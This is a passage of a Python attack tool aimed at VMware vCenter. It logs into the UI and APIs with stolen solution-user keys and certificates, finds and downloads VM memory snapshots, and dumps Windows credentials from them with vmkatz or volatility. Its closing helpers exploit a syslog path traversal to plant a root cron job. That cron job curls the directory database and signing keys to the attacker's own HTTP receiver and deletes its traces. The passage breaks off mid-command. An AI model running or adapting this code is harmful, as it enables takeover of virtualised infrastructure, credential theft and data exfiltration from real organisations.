                         domain: str, verbose: bool = False) -> tuple:
    """Authenticate to the vCenter UI using a real STS-issued bearer token.

    Issues a WS-Trust bearer token for the solution user (using the extracted
    private key and certificate), wraps the bare assertion in a minimal
    samlp:Response, and posts it to the ACS via an SP-initiated relay-state
    flow.  The STS-issued assertion passes the back-channel STS validation on
    patched 8.0.3 because it carries a real, Java-produced XML DSig signature.

    Returns (cookie_name, cookie_value, requests.Session).
    """
    import requests as req
    import uuid as _uuid
    from datetime import datetime, timezone
    req.packages.urllib3.disable_warnings()

    # Issue a real bearer token from the STS
    if verbose:
        print(f'[v] Issuing STS bearer token for solution user...')
    assertion_xml = sts_issue_bearer_token(target, sol_key_pem, sol_cert_pem,
                                           domain, verbose=verbose)
    if not assertion_xml:
        raise RuntimeError('STS did not issue a bearer token — wrong cert/key?')

    # Wrap the bare Assertion in a minimal samlp:Response.
    # The ACS (SsoValidationState.validate) expects a Response, not a bare Assertion;
    # the assertion's own signature covers only the Assertion element and is unaffected
    # by the wrapper.
    now_s   = datetime.now(timezone.utc).strftime('%Y-%m-%dT%H:%M:%S.000Z')
    m_id    = re.search(r'ID="([^"]+)"', assertion_xml)
    resp_id = f'_resp{m_id.group(1)}' if m_id else f'_resp{_uuid.uuid4().hex}'
    m_iss   = re.search(r'<(?:saml2?:)?Issuer[^>]*>([^<]+)</(?:saml2?:)?Issuer>', assertion_xml)
    issuer  = m_iss.group(1) if m_iss else f'https://{target}/websso/SAML2/Metadata/{domain}'

    response_xml = (
        '<?xml version="1.0" encoding="UTF-8"?>'
        '<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol"'
        f' Destination="https://{target}/ui/saml/websso/sso"'
        f' ID="{resp_id}" IssueInstant="{now_s}" Version="2.0">'
        f'<saml2:Issuer xmlns:saml2="urn:oasis:names:tc:SAML:2.0:assertion">{issuer}</saml2:Issuer>'
        '<samlp:Status>'
        '<samlp:StatusCode Value="urn:oasis:names:tc:SAML:2.0:status:Success"/>'
        '</samlp:Status>'
        + assertion_xml +
        '</samlp:Response>'
    ).encode()

    # SP-initiated relay-state flow so LogonProcessorImpl finds a RequestCache entry
    s = req.Session()
    s.verify = False
    r1 = s.get(f'https://{target}/ui/login', allow_redirects=False, timeout=10)
    loc = r1.headers.get('Location', '')
    if verbose:
        print(f'[v] /ui/login → {r1.status_code}  Location: {loc[:100]}')
    # Some deployments redirect /ui/login without a RelayState; post without it
    # rather than aborting (the ACS is the arbiter, caller verifies the session).
    m_rs = re.search(r'RelayState=([^&\s]+)', loc)
    relay_state = urllib.parse.unquote(m_rs.group(1)) if m_rs else ''
    if verbose:
        print(f'[v] Relay state: {relay_state[:60] or "(none)"}')

    saml_b64 = base64.encodebytes(response_xml).decode()
    r2 = s.post(
        f'https://{target}/ui/saml/websso/sso',
        data={'SAMLResponse': saml_b64, 'RelayState': relay_state},
        allow_redirects=True, timeout=15,
    )
    s._acs_final_url = r2.url
    if verbose:
        print(f'[v] ACS POST → {r2.status_code}  final URL: {r2.url}')

    for name in ('VSPHERE-UI-JSESSIONID', 'VSPHERE-CLIENT-SESSION-ID'):
        value = s.cookies.get(name)
        if value:
            return name, value, s

    set_cookie = ''
    for resp in getattr(r2, 'history', [r2]):
        set_cookie += resp.headers.get('Set-Cookie', '') + ' '
    set_cookie += r2.headers.get('Set-Cookie', '')
    for name in ('VSPHERE-UI-JSESSIONID', 'VSPHERE-CLIENT-SESSION-ID'):
        m = re.search(rf'{name}=([^;]+)', set_cookie)
        if m:
            s.cookies.set(name, m.group(1), domain=target, path='/ui')
            return name, m.group(1), s

    raise RuntimeError(f'No session cookie after solution-user SAML login (status={r2.status_code})')


def sol_creds_from_loot(loot_dir) -> tuple:
    """Locate solution user key/cert from the loot directory.

    Checks for vsphere-webclient.key/.crt (extracted from config_files.tar.gz
    or vmafd.json → afd.db).  Returns (key_pem, cert_pem) or (None, None).
    """
    from pathlib import Path as _P
    d = _P(loot_dir)
    for stem in ('vsphere-webclient', 'vcsoluser', 'machine'):
        k = d / f'{stem}.key'
        c = d / f'{stem}.crt'
        if k.exists() and c.exists():
            return k.read_text(), c.read_text()
    return None, None


# ─── REST API session ───────────────────────────────────────────────────────────

class VCenterSession:
    """
    Authenticated vCenter session.

    Authentication priority:
      1. Solution user WS-Trust chain: sol_key_pem + sol_cert_pem
         → STS SAML bearer token → SOAP LoginByToken → VIM session cookie
      2. SSO admin password (vcenter_pass) → Basic Auth → REST API token
      3. UI JSESSIONID only (limited — no REST/SOAP promotion)
    """

    def __init__(self, target: str, cookie_name: str, cookie_value: str,
                 vcenter_pass: str = None, domain: str = 'vsphere.local',
                 sol_key_pem: str = None, sol_cert_pem: str = None,
                 idp_cert_pem: str = None,
                 ui_session=None,
                 extra_sts_urls: list = None,
                 verbose: bool = False):
        import requests as _req
        _req.packages.urllib3.disable_warnings()
        self.target        = target
        self.base          = f'https://{target}'
        # Use the session from saml_login() if provided (preserves XSRF cookie),
        # otherwise create a fresh session and set the cookie manually.
        if ui_session is not None:
            self._s = ui_session
            self._s.verify = False
        else:
            self._s = _req.Session()
            self._s.verify = False
            self._s.cookies.set(cookie_name, cookie_value)
        self._cookie_name  = cookie_name
        self._cookie_value = cookie_value
        self._api_token    = None
        self._vcenter_pass = vcenter_pass
        self._sso_domain   = domain
        self._ds_auth      = None
        self._vim_cookie   = None   # vmware_soap_session value from LoginByToken
        self._verbose      = verbose
        self._cert_stale   = False  # set True when backup cert != live signing cert
        self._ui_session_valid = False  # set True after h5-config confirms hasUserSession

        if vcenter_pass:
            self._ds_auth = (f'administrator@{domain}', vcenter_pass)

        # Detect signing cert staleness (rotated since backup was taken)
        if idp_cert_pem:
            self._cert_stale = check_signing_cert_staleness(target, idp_cert_pem)
            if self._cert_stale:
                print('[!] Backup signing cert does NOT match live STS cert — LoginByToken will fail.')

        # Check if the UI session is fully authenticated (h5-config hasUserSession:true)
        # This requires a CURRENT backup (cert not stale), and a valid SAML assertion.
        # When true: psc-ui API calls for user creation work without any password.
        try:
            r = self._s.get(f'https://{target}/ui/config/h5-config',
                            params={'debug': 'false'}, timeout=10)
            if r.ok:
                cfg = r.json()
                if cfg.get('hasUserSession'):
                    self._ui_session_valid   = True
                    self._ui_client_id       = cfg.get('clientId', '')
                    self._ui_xsrf_hdr        = cfg.get('xsrfHeaderName', 'X-VSPHERE-UI-XSRF-TOKEN')
                    self._ui_xsrf_cookie     = cfg.get('xsrfCookieName', 'VSPHERE-UI-XSRF-TOKEN')
                elif verbose:
                    print('[!] h5-config: hasUserSession=false — STS back-channel rejected forged token')
            elif verbose:
                print(f'[!] h5-config: {r.status_code} {r.text[:120]}')
        except Exception as e:
            if verbose:
                print(f'[!] h5-config check failed: {e}')

        # Try solution user chain first (passwordless)
        if sol_key_pem and sol_cert_pem and not self._cert_stale:
            self._try_solution_user_auth(sol_key_pem, sol_cert_pem, domain)

        # Fall back to admin password REST API if solution user failed
        if not self._api_token and vcenter_pass:
            self._exchange_for_api_token()

    def _try_solution_user_auth(self, key_pem: str, cert_pem: str, domain: str):
        """WS-Trust → SAML → (LoginByToken VIM session) + (HoK SIGN REST API token)."""
        saml_xml = sts_issue_bearer_token(self.target, key_pem, cert_pem, domain,
                                           verbose=self._verbose)
        if not saml_xml:
            return

        vname, vcookie = loginbytoken_soap(self.target, saml_xml,
                                            verbose=self._verbose)
        if vcookie:
            self._vim_cookie = vcookie
            self._s.cookies.set('vmware_soap_session', vcookie)
            self._ds_auth = None  # cookie auth, not basic auth

        # Also try VAPI REST API via HoK SAML SIGN auth (gives vmware-api-session-id)
        api_tok = acquire_rest_api_token(self.target, key_pem, cert_pem, domain,
                                          verbose=self._verbose)
        if api_tok:
            self._api_token = api_tok
            self._s.headers['vmware-api-session-id'] = api_tok

    def _exchange_for_api_token(self):
        if self._api_token or not self._vcenter_pass:
            return self._api_token
        cred = base64.b64encode(
            f'administrator@{self._sso_domain}:{self._vcenter_pass}'.encode()
        ).decode()
        for url in [f'{self.base}/api/session',
                    f'{self.base}/rest/com/vmware/cis/session']:
            r = self._s.post(url, headers={
                'Authorization': f'Basic {cred}',
                'Content-Type': 'application/json',
            })
            if r.status_code in (200, 201):
                tok = r.json() if isinstance(r.json(), str) else r.json().get('value')
                if tok:
                    self._api_token = tok
                    self._s.headers['vmware-api-session-id'] = tok
                    print('[+] REST API token obtained via admin password')
                    return tok
        if self._verbose: print('[!] REST API token exchange failed — check -vcenter-pass')
        return None

    def get(self, path, **kw):
        return self._s.get(f'{self.base}{path}', **kw)

    def post(self, path, **kw):
        return self._s.post(f'{self.base}{path}', **kw)

    def download(self, url: str, dest: Path, auth=None):
        """Single-stream fallback download with 16MB chunks and MB/s progress."""
        kw = {'stream': True, 'verify': False}
        if auth:
            kw['auth'] = auth
        elif self._ds_auth:
            kw['auth'] = self._ds_auth

        with self._s.get(url, **kw) as r:
            r.raise_for_status()
            total = int(r.headers.get('Content-Length', 0))
            wrote = 0
            t0    = time.monotonic()
            with open(dest, 'wb') as fh:
                for chunk in r.iter_content(16 << 20):
                    fh.write(chunk)
                    wrote += len(chunk)
                    elapsed = time.monotonic() - t0 or 0.001
                    rate    = wrote / elapsed
                    if total:
                        pct = wrote * 100 // total
                        print(f'\r  {wrote>>20} / {total>>20} MB ({pct}%) {rate/(1<<20):.1f} MB/s',
                              end='', flush=True)
            print()
        return dest


# ─── parallel download ─────────────────────────────────────────────────────────

def _download_parallel(url: str, dest: Path, session, auth=None, workers: int = 8,
                       known_size: int = None, ranges: str = None) -> Path:
    """Parallel range-request download. Falls back to single-stream when needed."""
    import errno as _errno
    kw = {'verify': False, 'timeout': 30}
    if auth:
        kw['auth'] = auth

    if known_size is not None:
        total = known_size
        accept_ranges = (ranges or '').lower()
    else:
        head = session.head(url, **kw)
        head.raise_for_status()
        total         = int(head.headers.get('Content-Length', 0))
        accept_ranges = head.headers.get('Accept-Ranges', '').lower()

    # Pre-flight disk space check
    if total:
        free = shutil.disk_usage(dest.parent).free
        if free < total:
            raise OSError(_errno.ENOSPC,
                          f'Not enough disk space: need {total>>20} MB, '
                          f'have {free>>20} MB free in {dest.parent}')

    if not total or accept_ranges != 'bytes' or total < (128 << 20):
        t0 = time.monotonic()
        wrote = 0
        with session.get(url, stream=True, **kw) as r:
            r.raise_for_status()
            with open(dest, 'wb') as fh:
                for chunk in r.iter_content(16 << 20):
                    fh.write(chunk)
                    wrote += len(chunk)
                    elapsed = time.monotonic() - t0 or 0.001
                    rate    = wrote / elapsed
                    if total:
                        pct = wrote * 100 // total
                        print(f'\r  {wrote>>20} / {total>>20} MB ({pct}%) {rate/(1<<20):.1f} MB/s',
                              end='', flush=True)
        print()
        return dest

    # Pre-allocate
    with open(dest, 'wb') as fh:
        fh.seek(total - 1)
        fh.write(b'\x00')

    done  = [0]
    lock  = threading.Lock()
    abort = threading.Event()
    chunk_sz = (total + workers - 1) // workers

    def _fetch(start: int, end: int):
        headers = {'Range': f'bytes={start}-{end}'}
        try:
            with session.get(url, headers=headers, stream=True,
                             verify=False, timeout=120, auth=auth) as r:
                r.raise_for_status()
                pos = start
                with open(dest, 'r+b') as fh:
                    for chunk in r.iter_content(16 << 20):
                        if abort.is_set():
                            return
                        fh.seek(pos)
                        fh.write(chunk)
                        pos += len(chunk)
                        with lock:
                            done[0] += len(chunk)
        except OSError as e:
            if e.errno == _errno.ENOSPC:
                abort.set()
        except Exception:
            abort.set()

    threads = []
    for i in range(workers):
        s = i * chunk_sz
        e = min(s + chunk_sz - 1, total - 1)
        t = threading.Thread(target=_fetch, args=(s, e), daemon=True)
        t.start()
        threads.append(t)

    t0 = time.monotonic()
    def _progress():
        while any(t.is_alive() for t in threads):
            elapsed = time.monotonic() - t0 or 0.001
            d = done[0]
            rate = d / elapsed
            pct  = d * 100 // total if total else 0
            print(f'\r  {d>>20} / {total>>20} MB ({pct}%) {rate/(1<<20):.1f} MB/s',
                  end='', flush=True)
            time.sleep(0.5)
    pt = threading.Thread(target=_progress, daemon=True)
    pt.start()

    for t in threads:
        t.join()
    pt.join(timeout=1)
    print()

    if abort.is_set():
        dest.unlink(missing_ok=True)
        raise OSError(_errno.ENOSPC, f'Download aborted — no space left on device')

    return dest


# ─── credential extraction ─────────────────────────────────────────────────────

def _extract_creds(vmem_path: Path, output_dir: Path):
    stem    = vmem_path.stem
    outfile = output_dir / f'{stem}_creds.txt'

    # Pass .vmem to vmkatz — it auto-discovers the .vmsn companion in the same dir.
    # Fall back to .vmsn only when .vmem is missing (disk-only snapshot edge case).
    vmsn_path = vmem_path.with_suffix('.vmsn')
    if vmem_path.exists():
        input_files = [str(vmem_path)]
    elif vmsn_path.exists():
        print('    [!] .vmem not found — trying .vmsn (disk-only snapshot may yield no creds)')
        input_files = [str(vmsn_path)]
    else:
        print('    [!] Neither .vmem nor .vmsn found — skipping')
        return

    vmkatz_bin = shutil.which('vmkatz')
    if vmkatz_bin:
        print(f'    [*] vmkatz {" ".join(Path(f).name for f in input_files)}')
        try:
            r = subprocess.run(
                [vmkatz_bin] + input_files,
                capture_output=True, text=True, timeout=600,
            )
            out = (r.stdout + r.stderr).strip()
            if out:
                print(out)
                outfile.write_text(out)
                print(f'\n    [+] Saved to {outfile}')
            else:
                print('    [-] No credentials extracted — VM may not have been logged into yet')
        except subprocess.TimeoutExpired:
            print('    [!] vmkatz timed out')
        except Exception as e:
            print(f'    [!] vmkatz error: {e}')
        return

    # Fallback: volatility3
    vol = shutil.which('vol') or shutil.which('vol3') or shutil.which('volatility3')
    if not vol:
        print('[!] vmkatz not found — build from https://github.com/nikaiw/VMkatz')
        print('[!] Fallback: pip install volatility3')
        return
    print('    [*] vmkatz not found — falling back to volatility3')
    combined = []
    for plugin in ('windows.registry.hashdump.Hashdump',
                   'windows.registry.lsadump.Lsadump',
                   'windows.cachedump.Cachedump'):
        print(f'    [*] {plugin}...')
        try:
            r = subprocess.run([vol, '-f', str(vmem_path), plugin],
                               capture_output=True, text=True, timeout=300)
            out = r.stdout.strip()
            if out:
                print(out)
                combined.append(f'# {plugin}\n{out}')
        except subprocess.TimeoutExpired:
            print(f'    [!] {plugin} timed out')
        except Exception as e:
            print(f'    [!] {plugin} error: {e}')
    if combined:
        outfile.write_text('\n\n'.join(combined))
        print(f'\n    [+] Saved to {outfile}')
    else:
        print('    [-] No credentials extracted — VM may not have been logged into yet')

# ─── interactive helpers ────────────────────────────────────────────────────────

def _prompt(msg: str) -> bool:
    try:
        ans = input(f'{msg} [Y/n] ').strip().lower()
        return ans in ('', 'y', 'yes')
    except (EOFError, KeyboardInterrupt):
        return False


def _select_vms(vms: list) -> list:
    for i, v in enumerate(vms, 1):
        name  = v.get('name', '?')
        state = v.get('power_state', v.get('powerState', '?'))
        mem   = v.get('memMB', '')
        print(f'  [{i}] {name}  ({state})  {mem} MB RAM')
    try:
        raw = input('[?] Select VMs to dump (1,2 or ALL): ').strip()
    except (EOFError, KeyboardInterrupt):
        return []
    if raw.upper() in ('A', 'ALL', ''):
        return vms
    selected = []
    for part in raw.split(','):
        part = part.strip()
        if part.isdigit():
            idx = int(part) - 1
            if 0 <= idx < len(vms):
                selected.append(vms[idx])
    return selected


def _select_snapshot_menu(entries: list, vm_name: str = '') -> tuple:
    """Snapshot selection menu. Returns ('existing', entry_dict) or ('new', None)."""
    if not entries:
        return ('new', None)

    label = vm_name or 'this VM'
    print(f'\n[*] Existing snapshots on {label} ({len(entries)}):')
    for i, e in enumerate(entries, 1):
        dt  = e['create_time'].strftime('%Y-%m-%d %H:%M UTC') if e['create_time'] else 'unknown'
        mem = '[mem]' if e.get('has_memory') else '[disk only — no creds]'
        print(f'  [{i}] {e["name"]}  ({dt})  {mem}')
    print(f'  [N] Create new snapshot  [mem]')
    try:
        raw = input('[?] Select snapshot (1/N): ').strip()
    except (EOFError, KeyboardInterrupt):
        return ('new', None)

    if raw.upper() in ('N', ''):
        return ('new', None)
    if raw.isdigit():
        idx = int(raw) - 1
        if 0 <= idx < len(entries):
            return ('existing', entries[idx])

    print('[!] Invalid selection — creating new snapshot')
    return ('new', None)


# ─── snapshot enumeration ──────────────────────────────────────────────────────

def _parse_vmsd(text: str) -> list:
    """Parse .vmsd file text into a list of {stem, name, create_time} sorted oldest→newest."""
    entries = {}
    for line in text.splitlines():
        m = re.match(r'(snapshot\d+)\.(\w+)\s*=\s*"([^"]*)"', line.strip())
        if m:
            key, field, val = m.group(1), m.group(2), m.group(3)
            entries.setdefault(key, {})[field] = val

    result = []
    for snap_key in entries.keys():
        e = entries[snap_key]
        filename = e.get('filename', '')
        if not filename:
            continue
        stem = filename.rsplit('.', 1)[0] if '.' in filename else filename
        name = e.get('displayName', stem)
        hi   = int(e.get('createTimeHigh', '0') or '0')
        lo   = int(e.get('createTimeLow',  '0') or '0')
        ft   = ((hi & 0xFFFFFFFF) << 32) | (lo & 0xFFFFFFFF)
        ct   = datetime.utcfromtimestamp(ft / 10_000_000 - 11644473600) if ft > 0 else None
        result.append({'stem': stem, 'name': name, 'create_time': ct})
    result.sort(key=lambda e: e['create_time'] or datetime(1970, 1, 1))
    return result


def _discover_existing_snapshots(vc: 'VCenterSession', vm_name: str,
                                  snap_info: dict = None,
                                  verbose: bool = False,
                                  vm_path: str = '') -> list:
    """Return existing snapshot entries [{stem, name, create_time}] sorted oldest→newest."""
    # Parse datastore name and actual folder path from vm_path: "[ds_name] folder/vm.vmx"
    ds_from_path     = ''
    folder_from_path = ''
    if vm_path:
        m = re.match(r'\[([^\]]+)\]\s+(.+)/[^/]+\.vmx\b', vm_path, re.I)
        if m:
            ds_from_path     = m.group(1)
            folder_from_path = m.group(2)
        else:
            m2 = re.match(r'\[([^\]]+)\]', vm_path)
            if m2:
                ds_from_path = m2.group(1)

    folder_candidates = list(dict.fromkeys(
        f for f in [folder_from_path, vm_name] if f
    ))

    ds_names = []
    for path in ['/api/vcenter/datastore', '/rest/vcenter/datastore']:
        r = vc.get(path)
        if r.status_code == 200:
            data    = r.json()
            ds_list = data if isinstance(data, list) else data.get('value', [])
            ds_names = [ds.get('name', '') for ds in ds_list if ds.get('name')]
            if ds_names:
                break
    if ds_from_path and ds_from_path not in ds_names:
        ds_names.insert(0, ds_from_path)
    if not ds_names:
        ds_names = ['datastore1', 'vsanDatastore', 'local']

    # Query actual datacenter names via SOAP if we have a VIM session
    dc_names = []
    if vc._vim_cookie:
        dc_names = soap_get_datacenter_names(vc.target, vc._vim_cookie)
    if not dc_names:
        dc_names = ['ha-datacenter', 'Datacenter', 'datacenter']
    snap_re    = re.compile(r'[Ss]napshot(\d+)\.(vmem|vmsn|vmss)$', re.I)
    found_dc   = None
    found_ds   = None
    found_folder = None
    by_num: dict = {}

    for dc in dc_names:
        if by_num:
            break
        for ds in ds_names:
            if by_num:
                break
            for folder in folder_candidates:
                dir_url = (f'https://{vc.target}/folder/{urllib.parse.quote(folder, safe="/")}/'
                           f'?dcPath={urllib.parse.quote(dc)}&dsName={urllib.parse.quote(ds)}')
                try:
                    r = vc._s.get(dir_url, auth=vc._ds_auth, timeout=5)
                    if r.status_code != 200:
                        continue
                    for n in re.findall(r'/([^/"?]+\.v(?:mem|msn|mss))(?:[?"&])', r.text, re.I):
                        m = snap_re.search(n)
                        if m:
                            num = int(m.group(1))
                            by_num.setdefault(num, []).append(n)
                    if by_num:
                        found_dc, found_ds, found_folder = dc, ds, folder
                        break
                except Exception:
                    pass

    if not by_num:
        return []

    if verbose:
        print(f'[v] Directory listing ({found_dc}/{found_ds}/{found_folder}): '
              f'{sum(len(v) for v in by_num.values())} snapshot file(s) '
              f'across {len(by_num)} snapshot(s)')

    # Enrich with snapshot names + creation times
    # Primary: snap_info from soap_list_vms traversal (reliable ISO8601 timestamps)
    # Fallback: vmsd parsing (broken timestamps on vSphere 8.x, used when no VIM session)
    soap_info: dict = snap_info or {}

    vmsd_by_stem: dict = {}
    if not soap_info:
        vmsd_name = vm_name.rsplit('/', 1)[-1]  # bare name for the .vmsd filename
        vmsd_url = (f'https://{vc.target}/folder/{urllib.parse.quote(found_folder, safe="/")}'
                    f'/{urllib.parse.quote(vmsd_name)}.vmsd'
                    f'?dcPath={urllib.parse.quote(found_dc)}&dsName={urllib.parse.quote(found_ds)}')
        try:
            r = vc._s.get(vmsd_url, auth=vc._ds_auth, timeout=5)
            if r.status_code == 200 and r.text.strip():
                for e in _parse_vmsd(r.text):
                    vmsd_by_stem[e['stem']] = e
        except Exception:
            pass

    result = []
    for num in sorted(by_num.keys()):
        files = by_num[num]
        vmsn  = next((f for f in files if f.lower().endswith('.vmsn')), None)
        vmem  = next((f for f in files if f.lower().endswith('.vmem')), None)
        stem  = (vmsn.rsplit('.', 1)[0] if vmsn
                 else next(iter(files)).rsplit('.', 1)[0])
        if soap_info and num in soap_info:
            name = soap_info[num]['name']
            ct   = soap_info[num]['create_time']
        else:
            meta = vmsd_by_stem.get(stem, {})
            name = meta.get('name', stem)
            ct   = meta.get('create_time')
        result.append({'stem': stem, 'name': name, 'create_time': ct,
                       'has_memory': vmem is not None})
    return result


# ─── datastore download ─────────────────────────────────────────────────────────

def _download_memory_files(vc: 'VCenterSession', vm_name: str, vm_path: str,
                            output_dir: Path, verbose: bool = False,
                            target_names: list = None,
                            esxi_host: str = None) -> list:
    output_dir.mkdir(parents=True, exist_ok=True)

    # Parse datastore name and actual folder path from vm_path: "[ds_name] folder/vm.vmx"
    ds_from_path  = ''
    folder_from_path = ''
    if vm_path:
        m = re.match(r'\[([^\]]+)\]\s+(.+)/[^/]+\.vmx\b', vm_path, re.I)
        if m:
            ds_from_path     = m.group(1)
            folder_from_path = m.group(2)
        else:
            m2 = re.match(r'\[([^\]]+)\]', vm_path)
            if m2:
                ds_from_path = m2.group(1)

    # Try vmPath folder first, then fall back to display name
    folder_candidates = list(dict.fromkeys(
        f for f in [folder_from_path, vm_name] if f
    ))

    ds_names = []
    for path in ['/api/vcenter/datastore', '/rest/vcenter/datastore']:
        r = vc.get(path)
        if r.status_code == 200:
            data    = r.json()
            ds_list = data if isinstance(data, list) else data.get('value', [])
            ds_names = [ds.get('name', '') for ds in ds_list if ds.get('name')]
            if ds_names:
                break
    if ds_from_path and ds_from_path not in ds_names:
        ds_names.insert(0, ds_from_path)
    if not ds_names:
        ds_names = ['datastore1', 'vsanDatastore', 'local']

    # Query actual datacenter names via SOAP if we have a VIM session
    dc_names = []
    if vc._vim_cookie:
        dc_names = soap_get_datacenter_names(vc.target, vc._vim_cookie)
    if not dc_names:
        dc_names = ['ha-datacenter', 'Datacenter', 'datacenter']

    print(f'\n[*] Searching datastores for {vm_name} memory files...')
    downloaded = []

    found = False
    for dc in dc_names:
        if found:
            break
        for ds in ds_names:
            if found:
                break
            for folder in folder_candidates:
                dir_url = (f'https://{vc.target}/folder/{urllib.parse.quote(folder, safe="/")}/'
                           f'?dcPath={urllib.parse.quote(dc)}&dsName={urllib.parse.quote(ds)}')
                try:
                    r = vc._s.get(dir_url, auth=vc._ds_auth, timeout=5)
                    if r.status_code != 200:
                        continue
                    all_names = list(dict.fromkeys(
                        re.findall(r'/([^/"?]+\.v(?:mem|msn|mss))(?:[?"&])', r.text, re.I)
                    ))

                    # Filter to specific target files, or fall back to highest snapshot number
                    if target_names:
                        names = [n for n in all_names if n in target_names]
                        if not names:
                            continue
                    else:
                        snap_re  = re.compile(r'[Ss]napshot(\d+)\.(vmem|vmsn|vmss)$', re.I)
                        by_num   = {}
                        non_snap = []
                        for n in all_names:
                            m = snap_re.search(n)
                            if m:
                                num = int(m.group(1))
                                by_num.setdefault(num, []).append(n)
                            else:
                                non_snap.append(n)
                        if by_num:
                            names = by_num[max(by_num)]
                        elif non_snap:
                            names = non_snap
                        else:
                            continue

                    # Always try to fetch the vmsn companion for each vmem even if
                    # it wasn't in the directory listing (timing / browser-index lag).
                    companions = [
                        n[:-5] + '.vmsn' for n in names
                        if n.lower().endswith('.vmem') and n[:-5] + '.vmsn' not in names
                    ]
                    names = names + companions

                    for fname in names:
                        dest = output_dir / fname
                        got = False

                        # vCenter first — supports Accept-Ranges (parallel chunks)
                        url = (
                            f'https://{vc.target}/folder/'
                            f'{urllib.parse.quote(folder, safe="/")}'
                            f'/{urllib.parse.quote(fname)}'
                            f'?dcPath={urllib.parse.quote(dc)}'
                            f'&dsName={urllib.parse.quote(ds)}')
                        try:
                            head = vc._s.head(
                                url, auth=vc._ds_auth, timeout=15)
                            if head.status_code == 200:
                                size = int(head.headers.get(
                                    'Content-Length', 0))
                                ar = head.headers.get('Accept-Ranges', '')
                                print(f'[+] Downloading {fname} '
                                      f'({size >> 20} MB) via vCenter ...')
                                _download_parallel(
                                    url, dest, vc._s, auth=vc._ds_auth,
                                    known_size=size, ranges=ar)
                                downloaded.append(dest)
                                got = True
                            else:
                                # HEAD can 404 for locked snapshot files; try streaming GET
                                print(f'[v] HEAD {head.status_code} for {fname}, trying GET ...')
                                r = vc._s.get(url, auth=vc._ds_auth,
                                              stream=True, timeout=15)
                                if r.status_code == 200:
                                    size = int(r.headers.get(
                                        'Content-Length', 0))
                                    print(f'[+] Downloading {fname} '
                                          f'({size >> 20} MB) via vCenter '
                                          f'(streaming) ...')
                                    with open(dest, 'wb') as fh:
                                        for chunk in r.iter_content(
                                                chunk_size=1 << 20):
                                            fh.write(chunk)
                                    downloaded.append(dest)
                                    got = True
                                else:
                                    print(f'[v] GET also {r.status_code} for {fname}')
                                r.close()
                        except OSError as e:
                            print(f'[-] {e}')
                            return downloaded
                        except Exception as e:
                            if verbose:
                                print(f'[v] vCenter download failed: {e}')

                        # ESXi fallback — single-stream, no range support
                        if not got and esxi_host and vc._vim_cookie:
                            esxi_url = (
                                f'https://{esxi_host}/folder/'
                                f'{urllib.parse.quote(folder, safe="/")}'
                                f'/{urllib.parse.quote(fname)}'
                                f'?dcPath=ha-datacenter'
                                f'&dsName={urllib.parse.quote(ds)}')
                            try:
                                esxi_s = _CGITicketSession(
                                    vc.target, vc._vim_cookie, verbose)
                                head = esxi_s.head(esxi_url, timeout=15)
                                if head.status_code == 200:
                                    size = int(head.headers.get(
                                        'Content-Length', 0))
                                    ar = head.headers.get('Accept-Ranges', '')
                                    print(f'[+] Downloading {fname} '
                                          f'({size >> 20} MB) via ESXi '
                                          f'fallback ...')
                                    _download_parallel(
                                        esxi_url, dest, esxi_s,
                                        known_size=size, ranges=ar)
                                    downloaded.append(dest)
                                    got = True
                                else:
                                    r = esxi_s.get(esxi_url, stream=True,
                                                   timeout=15)
                                    if r.status_code == 200:
                                        size = int(r.headers.get(
                                            'Content-Length', 0))
                                        print(f'[+] Downloading {fname} '
                                              f'({size >> 20} MB) via ESXi '
                                              f'(streaming) ...')
                                        with open(dest, 'wb') as fh:
                                            for chunk in r.iter_content(
                                                    chunk_size=1 << 20):
                                                fh.write(chunk)
                                        downloaded.append(dest)
                                        got = True
                                    r.close()
                            except Exception as e:
                                if verbose:
                                    print(f'[v] ESXi fallback failed: {e}')

                        if not got:
                            print(f'[-] Could not download {fname}')
                    found = bool(downloaded)
                    break  # found the right dc/ds/folder — stop trying other folders
                except Exception:
                    pass

    if not downloaded:
        print('[-] No memory files found in the datastore browser.')

    return downloaded


# ─── CVE-2026-59310 exploit helpers ─────────────────────────────────────────────


def _cve59310_send_syslog(target, tag, cron_body):
    """Send the syslog path-traversal payload to create a cron entry on the target."""
    ts = datetime.now(timezone.utc).strftime('%Y-%m-%dT%H:%M:%SZ')
    hostname = f"../../../../etc/cron.d/{tag}"
    payload = f"<134>1 {ts} {hostname} app - - - .\n{cron_body}"
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.sendto(payload.encode("latin-1"), (target, 514))
    s.close()


# ── HTTP mode (default): target pushes files to our receiver via curl ─────────

def _get_local_ip(target):
    """Determine which local IP has a route to the target (no traffic sent)."""
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect((target, 514))
        return s.getsockname()[0]
    finally:
        s.close()


def _cve59310_start_receiver(port, dest_dir):
    """Start an HTTP PUT receiver on our box in a background thread."""
    import http.server

    class _Handler(http.server.BaseHTTPRequestHandler):
        def do_PUT(self):
            filename = os.path.basename(self.path.lstrip('/'))
            if filename not in self.server.expected:
                self.send_response(403)
                self.end_headers()
                return
            length = int(self.headers.get('Content-Length', 0))
            dest = self.server.dest_dir / filename
            wrote = 0
            with open(dest, 'wb') as f:
                while wrote < length:
                    chunk = self.rfile.read(min(length - wrote, 16 << 20))
                    if not chunk:
                        break
                    f.write(chunk)
                    wrote += len(chunk)
            self.send_response(200)
            self.end_headers()
            self.server.received[filename] = dest
            sz = dest.stat().st_size
            print(f"[+] Received {filename} ({sz >> 20} MB)" if sz >= (1 << 20)
                  else f"[+] Received {filename} ({sz} bytes)")

        def log_message(self, *a):
            pass

    class _Receiver(http.server.HTTPServer):
        def __init__(self, port, dest):
            self.dest_dir = dest
            self.received = {}
            self.expected = {'data.mdb', 'vcsoluser.key', 'vcsoluser.crt'}
            super().__init__(('', port), _Handler)

    dest_dir.mkdir(parents=True, exist_ok=True)
    srv = _Receiver(port, dest_dir)
    t = threading.Thread(target=srv.serve_forever, daemon=True)
    t.start()
    return srv


def _cve59310_exploit_http(target, tag, lhost, port):
    """Send cron payload that curls target files to our receiver.

    The cron entry:
      1. Self-deletes cron files and resets rsyslog (first thing)
      2. Curls data.mdb + vcsoluser creds to our HTTP receiver
    No SSH key injected. No server deployed on target. No persistent artifacts.
    """
    cron_body = (
        f"* * * * * root "
        f"kill -HUP $(pgrep rsyslog) 2>/dev/null ; "
        f"rm -f /etc/cron.d/{tag}-syslog.log ; "
        f"rmdir /etc/cron.d/{tag} 2>/dev/null ; "
        f"curl -sT /storage/db/vmware-vmdir/data.mdb "
